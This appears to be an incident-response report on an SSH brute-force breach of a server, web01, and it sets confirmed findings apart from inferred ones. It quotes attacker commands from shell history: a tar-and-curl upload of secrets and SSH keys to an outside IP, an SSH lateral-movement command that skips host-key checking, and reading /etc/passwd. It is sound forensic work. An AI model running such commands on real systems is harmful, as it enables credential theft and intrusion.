## Investigation Summary

**web01 was successfully compromised via SSH brute force. Critical data was exfiltrated.**

### CONFIRMED Findings:

1. **Brute Force Attack (CONFIRMED)**
   - **Source IP:** 198.51.100.147
   - **Target:** deploy user account
   - **Method:** 46 failed password attempts (Apr 13, lines 225-270)
   - **Confidence:** High — directly verified in auth.log

2. **Account Breach (CONFIRMED)**
   - **Compromised user:** deploy
   - **Breach time:** Apr 13, 02:13:22
   - **Attack method:** Password brute force followed by successful login
   - **Confidence:** High — attacker authenticated after failed attempts from same IP

### INFERRED Findings (High Confidence):

3. **Data Exfiltration**
   - **What was taken:**
     - `/var/www/shop/.env` (application secrets, database credentials)
     - `/var/www/shop/config` (application configuration)
     - `/home/deploy/.ssh` (SSH private keys for lateral movement)
   - **Method:** tar.gz archive uploaded via curl to 198.51.100.147:8000
   - **Evidence:** Shell history shows attacker ran `tar czf /tmp/.c.tgz` and `curl -s -T /tmp/.c.tgz http://198.51.100.147:8000/u`
   - **Why confident:** Direct commands in compromised user's shell history

4. **Lateral Movement Attempt**
   - **Target:** Internal host 10.20.0.31 (likely another server)
   - **Method:** SSH using exfiltrated deploy keys with StrictHostKeyChecking=no
   - **Evidence:** Shell history shows `ssh -o StrictHostKeyChecking=no -i ~/.ssh/id_ed25519 deploy@10.20.0.31 'hostname; id'`
   - **Why confident:** Direct evidence in shell history

5. **System Reconnaissance**
   - Attacker ran `id`, `uname -a`, and `cat /etc/passwd`
   - Standard post-compromise behavior to understand the target environment

### Key Findings:

- **No persistence mechanisms** were found, suggesting the attacker's primary goal was data theft rather than establishing long-term access
- **Other user accounts** (alice, bob) show only normal access via SSH keys from internal IPs—not compromised
- **Lateral movement was attempted** using stolen SSH keys, but success cannot be determined from this evidence alone

### Critical Impact:

- **Database credentials and application secrets exposed** (from .env file)
- **SSH keys stolen** enabling potential further lateral movement into internal network
- **Application configuration exposed** potentially revealing additional vulnerabilities or infrastructure details